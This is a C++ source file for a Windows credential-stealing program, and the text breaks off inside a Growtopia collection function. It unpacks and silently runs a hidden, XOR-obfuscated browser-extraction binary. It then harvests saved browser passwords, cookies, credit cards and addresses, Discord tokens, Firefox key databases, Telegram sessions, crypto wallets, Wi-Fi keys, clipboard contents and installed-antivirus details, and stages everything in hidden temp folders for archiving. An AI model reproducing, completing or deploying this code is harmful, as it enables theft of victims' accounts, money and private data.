#include "stealer.hpp"
#include "antidebug.hpp"
#include "http.hpp"
#include "json.hpp"

#include <shlobj.h>
#include <winsvc.h>
#include <gdiplus.h>

#include <functional>
#include <cwchar>
#include <map>
#include <set>
#include <vector>
#include <string>

#define IDR_LEVATOR 100

// ===== helpers =====

static bool extract_resource(const std::wstring& out_path) {
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(IDR_LEVATOR), MAKEINTRESOURCEW(10));
    if (!hRes) return false;
    HGLOBAL hData = LoadResource(NULL, hRes);
    if (!hData) return false;
    const unsigned char* data = (const unsigned char*)LockResource(hData);
    DWORD size = SizeofResource(NULL, hRes);
    if (!data || !size) return false;
    // The embedded Chromelevator is XOR-obfuscated in the resource.
    const unsigned char key = 0xA7;
    std::vector<unsigned char> plain(size);
    for (DWORD i = 0; i < size; i++) plain[i] = data[i] ^ key;
    HANDLE hFile = CreateFileW(out_path.c_str(), GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_HIDDEN, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;
    DWORD written;
    WriteFile(hFile, plain.data(), size, &written, NULL);
    CloseHandle(hFile);
    return written == size;
}

static std::string pick(const Json& obj, std::initializer_list<const char*> keys) {
    std::string direct = obj.get_string_any(keys);
    if (!direct.empty()) return direct;
    std::vector<std::string> list;
    for (const char* k : keys) list.push_back(k);
    return json_deep_string(obj, list);
}

static void scan_discord_tokens(const std::string& text, std::set<std::string>& out) {
    // Keep printable ASCII only: this normalizes both plain UTF-8/ASCII and UTF-16LE
    // values (NUL-interleaved) into a contiguous token string.
    std::string s;
    s.reserve(text.size());
    for (unsigned char c : text) {
        if (c >= 0x20 && c < 0x7F) s += (char)c;
    }
    auto allowed = [](unsigned char c) {
        return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
               (c >= '0' && c <= '9') || c == '_' || c == '-' || c == '.';
    };
    size_t i = 0;
    while (i < s.size()) {
        if (!allowed((unsigned char)s[i])) { i++; continue; }
        size_t start = i;
        while (i < s.size() && allowed((unsigned char)s[i])) i++;
        std::string run = s.substr(start, i - start);
        if (run.rfind("mfa.", 0) == 0) run = run.substr(4);
        size_t p1 = run.find('.');
        if (p1 == std::string::npos) continue;
        size_t p2 = run.find('.', p1 + 1);
        if (p2 == std::string::npos) continue;
        if (run.find('.', p2 + 1) != std::string::npos) continue;
        size_t a = p1;
        size_t b = p2 - p1 - 1;
        size_t c = run.size() - p2 - 1;
        if (a >= 17 && a <= 40 && b == 6 && c >= 25 && c <= 120) out.insert(run);
    }
}

static std::string xml_tag(const std::string& xml, const std::string& tag) {
    std::string open = "<" + tag + ">";
    std::string close = "</" + tag + ">";
    size_t a = xml.find(open);
    if (a == std::string::npos) {
        size_t alt = xml.find("<" + tag + " ");
        if (alt != std::string::npos) {
            size_t gt = xml.find('>', alt);
            if (gt != std::string::npos) {
                size_t end = xml.find(close, gt);
                if (end != std::string::npos) {
                    std::string v = xml.substr(gt + 1, end - gt - 1);
                    while (!v.empty() && (v.back() == '\r' || v.back() == '\n' || v.back() == ' '))
                        v.pop_back();
                    return v;
                }
            }
        }
        return "";
    }
    a += open.size();
    size_t b = xml.find(close, a);
    if (b == std::string::npos) return "";
    return xml.substr(a, b - a);
}

static std::string replace_all(std::string s, const std::string& from, const std::string& to) {
    if (from.empty()) return s;
    size_t pos = 0;
    while ((pos = s.find(from, pos)) != std::string::npos) {
        s.replace(pos, from.size(), to);
        pos += to.size();
    }
    return s;
}

static std::string xml_unescape(std::string s) {
    s = replace_all(s, "&amp;", "&");
    s = replace_all(s, "&lt;", "<");
    s = replace_all(s, "&gt;", ">");
    s = replace_all(s, "&quot;", "\"");
    s = replace_all(s, "&apos;", "'");
    return s;
}

static bool save_jpeg_from_bitmap(HBITMAP hbmp, const std::wstring& path, int quality = 80) {
    Gdiplus::GdiplusStartupInput input;
    ULONG_PTR token = 0;
    if (Gdiplus::GdiplusStartup(&token, &input, NULL) != Gdiplus::Ok) return false;
    bool ok = false;
    {
        Gdiplus::Bitmap bmp(hbmp, (HPALETTE)NULL);
        if (bmp.GetLastStatus() == Gdiplus::Ok) {
            UINT count = 0, size = 0;
            Gdiplus::GetImageEncodersSize(&count, &size);
            if (size > 0 && count > 0) {
                std::vector<BYTE> buffer(size);
                Gdiplus::ImageCodecInfo* info = (Gdiplus::ImageCodecInfo*)buffer.data();
                if (Gdiplus::GetImageEncoders(count, size, info) == Gdiplus::Ok) {
                    CLSID clsid;
                    bool found = false;
                    for (UINT i = 0; i < count; i++) {
                        if (info[i].MimeType && wcscmp(info[i].MimeType, L"image/jpeg") == 0) {
                            clsid = info[i].Clsid;
                            found = true;
                            break;
                        }
                    }
                    if (found) {
                        Gdiplus::EncoderParameters params;
                        params.Count = 1;
                        params.Parameter[0].Guid = Gdiplus::EncoderQuality;
                        params.Parameter[0].Type = Gdiplus::EncoderParameterValueTypeLong;
                        params.Parameter[0].NumberOfValues = 1;
                        ULONG q = (ULONG)quality;
                        params.Parameter[0].Value = &q;
                        ok = bmp.Save(path.c_str(), &clsid, &params) == Gdiplus::Ok;
                    }
                }
            }
        }
    }
    Gdiplus::GdiplusShutdown(token);
    return ok;
}

// ===== ZIP input (implemented in exfil.cpp) =====

// ===== constructor =====

Stealer::Stealer() {
    Paths p;
    std::wstring id = rand_hex(8);
    zip_path = join_path(p.temp, L"sk_" + id + L".zip");
    staging_dir = join_path(p.temp, L"sd_" + id);
    ensure_directory(staging_dir);
    hide_path(staging_dir);
    data.staging_dir = staging_dir;
    data.has_screenshot = false;
    data.has_webcam = false;
    data.has_clipboard = false;
    data.interesting_files_count = 0;
}

// ===== cookies =====

void Stealer::load_cookies() {
    cookies_.clear();
    std::string content = read_file_bytes(join_path(staging_dir, L"cookies.txt"),
                                          128ULL * 1024 * 1024);
    if (content.empty()) return;
    CookieEntry cur;
    bool have = false;
    size_t pos = 0;
    while (pos <= content.size()) {
        size_t nl = content.find('\n', pos);
        std::string line = (nl == std::string::npos) ? content.substr(pos)
                                                     : content.substr(pos, nl - pos);
        if (!line.empty() && line.back() == '\r') line.pop_back();
        if (line.empty()) {
            if (have) { cookies_.push_back(cur); cur = CookieEntry(); have = false; }
        } else if (line.rfind("Host: ", 0) == 0) {
            if (have) { cookies_.push_back(cur); cur = CookieEntry(); }
            cur.host = line.substr(6);
            have = true;
        } else if (line.rfind("Name: ", 0) == 0) {
            cur.name = line.substr(6);
            have = true;
        } else if (line.rfind("Value: ", 0) == 0) {
            cur.value = line.substr(7);
            have = true;
        }
        if (nl == std::string::npos) break;
        pos = nl + 1;
    }
    if (have) cookies_.push_back(cur);
}

std::string Stealer::find_cookie(const std::string& domain, const std::string& name) const {
    std::string d = domain;
    for (auto& c : d) c = (char)tolower((unsigned char)c);
    for (const auto& e : cookies_) {
        if (e.value.empty()) continue;
        std::string host = e.host;
        for (auto& c : host) c = (char)tolower((unsigned char)c);
        std::string cname = e.name;
        for (auto& c : cname) c = (char)tolower((unsigned char)c);
        if (cname == name && host.find(d) != std::string::npos) return e.value;
    }
    return {};
}

// ===== Chromelevator JSON -> text =====

void Stealer::parse_json_to_file(const std::wstring& json_path,
                                 const std::wstring& out_path,
                                 int type) {
    std::string content = read_file_bytes(json_path, 64ULL * 1024 * 1024);
    if (content.empty()) return;

    static const std::vector<std::string> cand0 = {
        "url", "origin_url", "originUrl", "username", "username_value",
        "password", "password_value", "decrypted_password", "deciphered_password",
        "plain_password", "plaintext_password", "clear_password", "pass", "passwd",
        "pw", "pwd", "secret", "credential", "key", "login", "value",
    };
    static const std::vector<std::string> cand1 = {
        "host", "domain", "host_key", "name", "value", "encrypted_value",
    };
    static const std::vector<std::string> cand2 = {
        "number", "card_number", "cardNumber", "exp_month", "expirationMonth",
        "exp_year", "expirationYear", "cardholder_name", "cardholderName", "name",
    };
    static const std::vector<std::string> cand3 = {
        "url", "uri", "title", "visit_count", "visitCount",
    };
    static const std::vector<std::string> cand4 = {
        "address1", "address2", "address", "street", "city", "state", "zip",
        "postal_code", "country", "email", "phone", "company", "name",
    };
    const std::vector<std::string>& candidates =
        (type == 0) ? cand0 : (type == 1) ? cand1 : (type == 2) ? cand2
        : (type == 3) ? cand3 : cand4;

    std::vector<Json> docs = json_parse_documents(content);
    std::vector<const Json*> records;
    for (const auto& doc : docs) json_collect_records(doc, candidates, records);

    std::string result;
    int count = 0;
    for (const Json* obj : records) {
        if (type == 0) {
            std::string url = pick(*obj, {"url", "origin_url", "originUrl", "action_url"});
            std::string user = pick(*obj, {"username", "username_value", "user", "login", "email"});
            std::string pass = pick(*obj, {"password", "password_value", "decrypted_password",
                                           "decrypted", "deciphered_password", "plain_password",
                                           "plaintext_password", "clear_password", "pass",
                                           "passwd", "pw", "pwd", "secret", "credential",
                                           "key", "value"});
            if (url.empty() && user.empty() && pass.empty()) continue;
            result += "URL: " + url + "\r\n";
            result += "Username: " + user + "\r\n";
            result += "Password: " + pass + "\r\n\r\n";
            count++;
        } else if (type == 1) {
            std::string host = pick(*obj, {"host", "domain", "host_key"});
            std::string name = pick(*obj, {"name"});
            std::string value = pick(*obj, {"value", "encrypted_value"});
            if (name.empty()) continue;
            result += "Host: " + host + "\r\n";
            result += "Name: " + name + "\r\n";
            result += "Value: " + value + "\r\n\r\n";
            count++;
        } else if (type == 2) {
            std::string number = pick(*obj, {"number", "card_number", "cardNumber", "card"});
            std::string exp_m = pick(*obj, {"exp_month", "expirationMonth", "expMonth"});
            std::string exp_y = pick(*obj, {"exp_year", "expirationYear", "expYear"});
            std::string holder = pick(*obj, {"cardholder_name", "cardholderName", "name"});
            if (number.empty()) continue;
            result += "Card: " + number + "\r\n";
            result += "Expires: " + exp_m + "/" + exp_y + "\r\n";
            result += "Holder: " + holder + "\r\n\r\n";
            count++;
        } else if (type == 3) {
            std::string url = pick(*obj, {"url", "uri"});
            std::string title = pick(*obj, {"title"});
            std::string visits = pick(*obj, {"visit_count", "visitCount"});
            if (url.empty()) continue;
            result += "URL: " + url + "\r\n";
            if (!title.empty()) result += "Title: " + title + "\r\n";
            if (!visits.empty()) result += "Visits: " + visits + "\r\n";
            result += "\r\n";
            count++;
        } else {
            std::string name = pick(*obj, {"name", "full_name"});
            std::string a1 = pick(*obj, {"address1", "address", "street", "line1"});
            std::string a2 = pick(*obj, {"address2", "line2"});
            std::string city = pick(*obj, {"city", "town"});
            std::string state = pick(*obj, {"state", "province", "region"});
            std::string zip = pick(*obj, {"zip", "postal_code", "postcode", "zip_code"});
            std::string country = pick(*obj, {"country"});
            std::string email = pick(*obj, {"email"});
            std::string phone = pick(*obj, {"phone", "telephone", "phone_number"});
            std::string company = pick(*obj, {"company", "organization"});
            if (name.empty() && a1.empty() && city.empty() && email.empty() && phone.empty())
                continue;
            result += "Name: " + name + "\r\n";
            if (!company.empty()) result += "Company: " + company + "\r\n";
            if (!a1.empty()) result += "Address1: " + a1 + "\r\n";
            if (!a2.empty()) result += "Address2: " + a2 + "\r\n";
            if (!city.empty()) result += "City: " + city + "\r\n";
            if (!state.empty()) result += "State: " + state + "\r\n";
            if (!zip.empty()) result += "ZIP: " + zip + "\r\n";
            if (!country.empty()) result += "Country: " + country + "\r\n";
            if (!email.empty()) result += "Email: " + email + "\r\n";
            if (!phone.empty()) result += "Phone: " + phone + "\r\n";
            result += "\r\n";
            count++;
        }
    }
    if (count == 0) return;

    std::string header;
    if (type == 0) header = "[Passwords - " + std::to_string(count) + " found]\r\n\r\n";
    else if (type == 1) header = "[Cookies - " + std::to_string(count) + " found]\r\n\r\n";
    else if (type == 2) header = "[Credit Cards - " + std::to_string(count) + " found]\r\n\r\n";
    else if (type == 3) header = "[History - " + std::to_string(count) + " found]\r\n\r\n";
    else header = "[Addresses - " + std::to_string(count) + " found]\r\n\r\n";
    append_utf8_file(out_path, s2ws(header + result));
}

void Stealer::parse_profile_dir(const std::wstring& profile_dir) {
    struct FileSpec { const wchar_t* json; const wchar_t* txt; int type; };
    const FileSpec files[] = {
        {L"passwords.json", L"creds.txt", 0},
        {L"cookies.json", L"cookies.txt", 1},
        {L"payments.json", L"cards.txt", 2},
        {L"cards.json", L"cards.txt", 2},
        {L"credit_cards.json", L"cards.txt", 2},
        {L"addresses.json", L"addresses.txt", 4},
        {L"history.json", L"history.txt", 3},
    };
    for (const auto& f : files) {
        std::wstring json_path = join_path(profile_dir, f.json);
        if (!file_exists(json_path)) continue;
        std::wstring txt_path = join_path(staging_dir, f.txt);
        parse_json_to_file(json_path, txt_path, f.type);
    }
}

// ===== system info =====

void Stealer::collect_system_info() {
    wchar_t hostname[MAX_PATH] = {0}, username[MAX_PATH] = {0};
    DWORD size = MAX_PATH;
    GetComputerNameW(hostname, &size);
    size = MAX_PATH;
    GetUserNameW(username, &size);

    MEMORYSTATUSEX mem = {sizeof(mem)};
    GlobalMemoryStatusEx(&mem);
    SYSTEM_INFO sys;
    GetSystemInfo(&sys);

    std::wstring info;
    info += L"Hostname: " + std::wstring(hostname) + L"\r\n";
    info += L"Username: " + std::wstring(username) + L"\r\n";
    info += L"CPU Cores: " + std::to_wstring(sys.dwNumberOfProcessors) + L"\r\n";
    info += L"Architecture: " + std::wstring(sys.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64 ? L"x64" : L"x86") + L"\r\n";
    info += L"RAM (GB): " + std::to_wstring(mem.ullTotalPhys / (1024ULL * 1024 * 1024)) + L"\r\n";

    struct OsVersionInfo {
        DWORD size;
        DWORD major;
        DWORD minor;
        DWORD build;
        DWORD platform;
        wchar_t csd[128];
    } osv = {sizeof(OsVersionInfo), 0, 0, 0, 0, {0}};
    typedef LONG (WINAPI *RtlGetVersion_t)(void*);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (ntdll) {
        auto rtl_get_version = (RtlGetVersion_t)GetProcAddress(ntdll, "RtlGetVersion");
        if (rtl_get_version && rtl_get_version(&osv) == 0) {
            info += L"OS: Windows " + std::to_wstring(osv.major) + L"." +
                    std::to_wstring(osv.minor) + L"." + std::to_wstring(osv.build) + L"\r\n";
        }
    }
    ULONGLONG uptime_sec = GetTickCount64() / 1000;
    info += L"Uptime (s): " + std::to_wstring(uptime_sec) + L"\r\n";

    if (AntiDebug::is_connected()) {
        // Provider fallback chain: ipwhois is frequently rate-limited.
        std::string ip, country, city, isp;
        auto fetch_json = [](const wchar_t* host, const wchar_t* path, bool https) {
            return http_get_body(host, path, L"Accept: application/json\r\n", https, 8000);
        };
        {
            Json j = Json::parse(fetch_json(L"ipwhois.app", L"/json/", true));
            if (j.valid) {
                ip = j.get_string("ip");
                country = j.get_string("country");
                city = j.get_string("city");
                isp = j.get_string("isp");
            }
        }
        if (ip.empty()) {
            Json j = Json::parse(fetch_json(L"ipinfo.io", L"/json", true));
            if (j.valid) {
                ip = j.get_string("ip");
                city = j.get_string("city");
                country = j.get_string("country");
                isp = j.get_string("org");
            }
        }
        if (ip.empty()) {
            Json j = Json::parse(fetch_json(L"api.ipify.org", L"/?format=json", true));
            if (j.valid) ip = j.get_string("ip");
        }
        if (ip.empty()) {
            Json j = Json::parse(fetch_json(L"ifconfig.me", L"/all.json", true));
            if (j.valid) ip = j.get_string("ip_addr");
        }
        if (!ip.empty()) info += L"Public IP: " + s2ws(ip) + L"\r\n";
        if (!country.empty()) info += L"Country: " + s2ws(country) + L"\r\n";
        if (!city.empty()) info += L"City: " + s2ws(city) + L"\r\n";
        if (!isp.empty()) info += L"ISP: " + s2ws(isp) + L"\r\n";
    }

    data.system_info = info;
    write_utf8_file(join_path(staging_dir, L"system_info.txt"), data.system_info);
}

// ===== Discord tokens =====

void Stealer::collect_discord() {
    Paths p;
    const wchar_t* discord_paths[] = {
        L"discord\\Local Storage\\leveldb",
        L"discordptb\\Local Storage\\leveldb",
        L"discordcanary\\Local Storage\\leveldb",
        L"discord\\IndexedDB",
    };
    std::wstring bases[] = {p.appdata_roaming, p.appdata_local};
    std::set<std::string> tokens;

    for (auto& base : bases) {
        for (auto dp : discord_paths) {
            std::wstring full = join_path(base, dp);
            if (!dir_exists(full)) continue;
            WIN32_FIND_DATAW fd;
            std::wstring pattern = full + L"\\*";
            HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
            if (hFind == INVALID_HANDLE_VALUE) continue;
            do {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                std::wstring fname = fd.cFileName;
                auto dot = fname.find_last_of(L'.');
                if (dot == std::wstring::npos) continue;
                std::wstring ext = to_lower_w(fname.substr(dot));
                if (ext != L".ldb" && ext != L".log" && ext != L".sst") continue;
                std::wstring fp = join_path(full, fname);
                std::string content = read_file_bytes(fp, 8ULL * 1024 * 1024);
                if (!content.empty()) scan_discord_tokens(content, tokens);
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
    }

    std::wstring out;
    for (const auto& t : tokens) out += L"Token: " + s2ws(t) + L"\r\n";
    if (tokens.empty()) out = L"No Discord tokens found.\r\n";
    data.discord_accounts = L"Discord Accounts (" + std::to_wstring(tokens.size()) + L"):\r\n" + out;
    write_utf8_file(join_path(staging_dir, L"discord_tokens.txt"), data.discord_accounts);
}

// ===== antivirus =====

void Stealer::collect_antivirus() {
    Paths p;
    struct AvDir { const wchar_t* name; const wchar_t* dir; };
    const AvDir dirs[] = {
        {L"Avast Antivirus", L"Avast Software"},
        {L"AVG Antivirus", L"AVG"},
        {L"Avira Antivirus", L"Avira"},
        {L"Bitdefender Antivirus", L"Bitdefender"},
        {L"Kaspersky Antivirus", L"Kaspersky Lab"},
        {L"McAfee Antivirus", L"McAfee"},
        {L"Norton Antivirus", L"Norton"},
        {L"ESET NOD32 Antivirus", L"ESET"},
        {L"Trend Micro Antivirus", L"Trend Micro"},
        {L"Malwarebytes", L"Malwarebytes"},
        {L"Sophos Home", L"Sophos"},
        {L"Panda Dome", L"Panda Security"},
        {L"F-Secure SAFE", L"F-Secure"},
        {L"Webroot SecureAnywhere", L"Webroot"},
        {L"Comodo Antivirus", L"COMODO"},
        {L"360 Total Security", L"360 Security"},
    };
    std::set<std::wstring> found;
    for (const auto& av : dirs) {
        std::wstring paths[] = {
            join_path(p.program_files, av.dir),
            join_path(p.program_files_x86, av.dir),
            join_path(p.program_data, av.dir),
        };
        for (const auto& path : paths) {
            if (file_exists(path)) { found.insert(av.name); break; }
        }
    }

    struct AvService { const wchar_t* name; const wchar_t* svc; };
    const AvService services[] = {
        {L"Windows Defender", L"WinDefend"},
        {L"Avast Antivirus", L"AvastSvc"},
        {L"AVG Antivirus", L"AVG Antivirus"},
        {L"Avira Antivirus", L"Avira Service Host"},
        {L"Bitdefender Antivirus", L"bdservicehost"},
        {L"ESET NOD32 Antivirus", L"ekrn"},
        {L"McAfee Antivirus", L"McAfeeFramework"},
        {L"Norton Antivirus", L"NortonSecurity"},
        {L"Trend Micro Antivirus", L"TmListen"},
        {L"Malwarebytes", L"MBAMService"},
        {L"Sophos Home", L"Sophos"},
        {L"Panda Dome", L"PSANHost"},
        {L"F-Secure SAFE", L"F-Secure"},
        {L"Webroot SecureAnywhere", L"Webroot"},
        {L"Comodo Antivirus", L"cmdAgent"},
        {L"360 Total Security", L"QHSafeTray"},
    };
    SC_HANDLE scm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (scm) {
        for (const auto& svc : services) {
            SC_HANDLE h = OpenServiceW(scm, svc.svc, SERVICE_QUERY_STATUS);
            if (h) {
                found.insert(svc.name);
                CloseServiceHandle(h);
            }
        }
        CloseServiceHandle(scm);
    }

    std::wstring out;
    for (const auto& name : found) out += name + L"\r\n";
    if (out.empty()) out = L"None detected\r\n";
    data.antivirus_info = L"Antivirus:\r\n" + out;
    write_utf8_file(join_path(staging_dir, L"antivirus.txt"), data.antivirus_info);
}

// ===== browser bypass (Chromelevator) =====

bool Stealer::start_browser_bypass() {
    Paths p;
    std::wstring levator_path = join_path(p.temp, L"cl_" + rand_hex(8) + L".exe");
    if (!extract_resource(levator_path)) return false;
    hide_path(levator_path);

    std::wstring out_dir = join_path(p.temp, L"co_" + rand_hex(8));
    ensure_directory(out_dir);
    hide_path(out_dir);

    std::wstring cmd = L"\"" + levator_path + L"\" --kill -o \"" + out_dir + L"\" all";
    STARTUPINFOW si = {sizeof(si)};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {0};
    bool launched = CreateProcessW(NULL, &cmd[0], NULL, NULL, FALSE, CREATE_NO_WINDOW,
                                   NULL, NULL, &si, &pi) != 0;
    bool completed = false;
    if (launched) {
        DWORD wait = WaitForSingleObject(pi.hProcess, 120000);
        if (wait == WAIT_TIMEOUT) {
            TerminateProcess(pi.hProcess, 1);
            WaitForSingleObject(pi.hProcess, 5000);
        } else if (wait == WAIT_OBJECT_0) {
            completed = true;
        }
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    DeleteFileW(levator_path.c_str());
    if (!launched) {
        delete_path(out_dir);
        return false;
    }

    std::wstring browsers[] = {L"Chrome", L"Brave", L"Edge", L"Chrome Beta",
                               L"Opera", L"Vivaldi", L"Yandex"};
    bool any = false;
    for (auto& br : browsers) {
        std::wstring br_dir = join_path(out_dir, br);
        if (!dir_exists(br_dir)) continue;
        any = true;

        // Some Chromelevator layouts write the JSONs directly under <Browser>\.
        if (file_exists(join_path(br_dir, L"passwords.json")) ||
            file_exists(join_path(br_dir, L"cookies.json"))) {
            parse_profile_dir(br_dir);
        }

        WIN32_FIND_DATAW fd;
        std::wstring pattern = br_dir + L"\\*";
        HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
        if (hFind == INVALID_HANDLE_VALUE) continue;
        do {
            std::wstring pname = fd.cFileName;
            if (pname == L"." || pname == L"..") continue;
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
            std::wstring profile_dir = join_path(br_dir, pname);
            if (!file_exists(join_path(profile_dir, L"passwords.json")) &&
                !file_exists(join_path(profile_dir, L"cookies.json"))) continue;
            parse_profile_dir(profile_dir);
        } while (FindNextFileW(hFind, &fd));
        FindClose(hFind);
    }

    if (dir_exists(out_dir)) {
        copy_dir_recursive(out_dir, join_path(staging_dir, L"Chromelevator_Output"));
        delete_path(out_dir);
    }
    return any || completed;
}

// ===== Firefox (raw profile data for offline decryption) =====

void Stealer::collect_firefox() {
    Paths p;
    std::wstring profiles_dir = join_path(p.appdata_roaming, L"Mozilla\\Firefox\\Profiles");
    if (!dir_exists(profiles_dir)) return;
    std::wstring ini = join_path(p.appdata_roaming, L"Mozilla\\Firefox\\profiles.ini");
    if (file_exists(ini)) {
        ensure_directory(join_path(staging_dir, L"Firefox"));
        copy_file_to(ini, join_path(join_path(staging_dir, L"Firefox"), L"profiles.ini"));
    }
    std::wstring target_root = join_path(staging_dir, L"Firefox");
    ensure_directory(target_root);

    const wchar_t* files[] = {
        L"logins.json", L"logins.json.bak", L"key4.db", L"key3.db",
        L"cookies.sqlite", L"cookies.sqlite-wal", L"cookies.sqlite-shm",
        L"places.sqlite", L"places.sqlite-wal", L"places.sqlite-shm",
        L"prefs.js", L"formhistory.sqlite", L"webappsstore.sqlite",
        L"cert9.db", L"permissions.sqlite", L"storage.sqlite",
        L"extensions.json", L"sessionStore.jsonlz4", L"sessionstore.jsonlz4",
    };
    WIN32_FIND_DATAW fd;
    std::wstring pattern = profiles_dir + L"\\*";
    HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
    if (hFind == INVALID_HANDLE_VALUE) return;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        std::wstring pname = fd.cFileName;
        if (pname == L"." || pname == L"..") continue;
        std::wstring src_dir = join_path(profiles_dir, pname);
        std::wstring dst_dir = join_path(target_root, pname);
        bool copied = false;
        for (const wchar_t* fn : files) {
            std::wstring src = join_path(src_dir, fn);
            if (!file_exists(src)) continue;
            if (!copied) { ensure_directory(dst_dir); copied = true; }
            copy_file_to(src, join_path(dst_dir, fn));
        }
    } while (FindNextFileW(hFind, &fd));
    FindClose(hFind);
}

// ===== session files (games / apps / wallets) =====

void Stealer::collect_session_files() {
    Paths p;
    struct SessionItem {
        const wchar_t* name;
        std::vector<std::wstring> candidates;
        const wchar_t* type;
        bool is_file;
    };
    std::vector<SessionItem> items = {
        {L"Steam", {join_path(p.program_files, L"Steam\\config"),
                    join_path(p.program_files_x86, L"Steam\\config")}, L"Game", false},
        {L"Epic_Saved", {join_path(p.appdata_roaming, L"Epic\\EpicGamesLauncher\\Saved")}, L"Game", false},
        {L"Epic_Local", {join_path(p.appdata_local, L"Epic Games Launcher\\Saved"),
                         join_path(p.appdata_local, L"EpicGamesLauncher\\Saved")}, L"Game", false},
        {L"Ubisoft_Launcher", {join_path(p.appdata_roaming, L"Ubisoft\\Ubisoft Game Launcher")}, L"Game", false},
        {L"Ubisoft_Local", {join_path(p.appdata_local, L"Ubisoft Game Launcher")}, L"Game", false},
        {L"tdata", {join_path(p.appdata_roaming, L"Telegram Desktop\\tdata")}, L"App", false},
        {L"Exodus", {join_path(p.appdata_roaming, L"Exodus\\exodus.wallet")}, L"Wallet", true},
        {L"Electrum", {join_path(p.appdata_roaming, L"Electrum\\wallets")}, L"Wallet", false},
    };

    for (auto& s : items) {
        std::wstring src;
        for (const auto& c : s.candidates) {
            if (file_exists(c)) { src = c; break; }
        }
        if (src.empty()) continue;

        std::wstring dest = join_path(staging_dir, s.name);
        if (s.is_file) {
            ensure_directory(dest);
            std::wstring file_name = src.substr(src.find_last_of(L"\\/") + 1);
            if (!copy_file_to(src, join_path(dest, file_name))) continue;
        } else {
            if (!copy_dir_recursive(src, dest)) continue;
        }
        std::wstring type(s.type);
        if (type == L"Wallet") data.session_wallets += std::wstring(s.name) + L"\r\n";
        else if (type == L"Game") data.session_games += std::wstring(s.name) + L"\r\n";
        else if (type == L"App") data.session_apps += std::wstring(s.name) + L"\r\n";
    }
}

// ===== Wi-Fi (XML export, locale independent) =====

void Stealer::collect_wifi() {
    Paths p;
    std::wstring dir = temp_subdir(L"wf_");
    std::wstring netsh = join_path(p.system32, L"netsh.exe");
    std::wstring cmd = L"\"" + netsh + L"\" wlan export profile key=clear folder=\"" + dir + L"\"";
    run_process(cmd, 25000);

    std::wstring out = L"WiFi Networks Found:\r\n\r\n";
    int count = 0;

    WIN32_FIND_DATAW fd;
    std::wstring pattern = join_path(dir, L"*.xml");
    HANDLE hFind = FindFirstFileW(pattern.c_str(), &fd);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            std::wstring fp = join_path(dir, fd.cFileName);
            std::string raw = read_file_bytes(fp, 4ULL * 1024 * 1024);
            if (raw.empty()) continue;
            std::string xml = decode_text_bytes(raw);
            std::string name = xml_unescape(xml_tag(xml, "name"));
            std::string key = xml_unescape(xml_tag(xml, "keyMaterial"));
            if (name.empty()) continue;
            out += L"--- " + s2ws(name) + L" ---\r\n";
            if (!key.empty()) out += L"Key: " + s2ws(key) + L"\r\n";
            out += L"\r\n";
            count++;
        } while (FindNextFileW(hFind, &fd));
        FindClose(hFind);
    }

    if (count == 0) {
        // Fallback: profile names only (English output; keys are unavailable this way).
        std::wstring tmp = join_path(p.temp, L"np_" + rand_hex(8) + L".txt");
        run_capture(netsh, L"wlan show profiles", tmp, 10000);
        std::string raw = read_file_bytes(tmp, 4ULL * 1024 * 1024);
        DeleteFileW(tmp.c_str());
        std::string text = oem_to_utf8(raw);
        size_t pos = 0;
        while ((pos = text.find("All User Profile", pos)) != std::string::npos) {
            size_t colon = text.find(':', pos);
            if (colon == std::string::npos) break;
            size_t end = text.find('\n', colon);
            if (end == std::string::npos) end = text.size();
            std::string name = text.substr(colon + 1, end - colon - 1);
            while (!name.empty() && (name.back() == '\r' || name.back() == ' ' || name.back() == '\t'))
                name.pop_back();
            while (!name.empty() && (name.front() == ' ' || name.front() == '\t'))
                name.erase(name.begin());
            if (!name.empty()) {
                out += L"--- " + s2ws(name) + L" ---\r\n";
                count++;
            }
            pos = end;
        }
    }
    if (count == 0) out += L"No WiFi profiles found.\r\n";

    write_utf8_file(join_path(staging_dir, L"wifi.txt"), out);
    if (count > 0) {
        copy_dir_recursive(dir, join_path(staging_dir, L"WiFi"));
    }
    delete_path(dir);
}

// ===== clipboard / growtopia / system commands =====

void Stealer::collect_clipboard() {
    std::wstring out = L"=== Clipboard Content ===\r\n\r\n";
    bool found = false;
    if (OpenClipboard(NULL)) {
        HANDLE hData = GetClipboardData(CF_UNICODETEXT);
        if (hData) {
            wchar_t* pData = (wchar_t*)GlobalLock(hData);
            if (pData) {
                out += pData;
                out += L"\r\n";
                found = true;
                GlobalUnlock(hData);
            }
        }
        if (!found) {
            hData = GetClipboardData(CF_TEXT);
            if (hData) {
                char* pData = (char*)GlobalLock(hData);
                if (pData) {
                    out += s2ws(oem_to_utf8(std::string(pData)));
                    out += L"\r\n";
                    found = true;
                    GlobalUnlock(hData);
                }
            }
        }
        hData = GetClipboardData(CF_HDROP);
        if (hData) {
            wchar_t file_buf[MAX_PATH];
            UINT files = DragQueryFileW((HDROP)hData, 0xFFFFFFFF, NULL, 0);
            for (UINT i = 0; i < files && i < 50; i++) {
                if (DragQueryFileW((HDROP)hData, i, file_buf, MAX_PATH)) {
                    out += file_buf;
                    out += L"\r\n";
                    found = true;
                }
            }
        }
        CloseClipboard();
    }
    if (!found) out += L"(empty or non-text clipboard)\r\n";
    out += L"\r\n";
    data.has_clipboard = found;
    write_utf8_file(join_path(staging_dir, L"clipboard.txt"), out);
}

void Stealer::collect_growtopia() {
    Paths p;
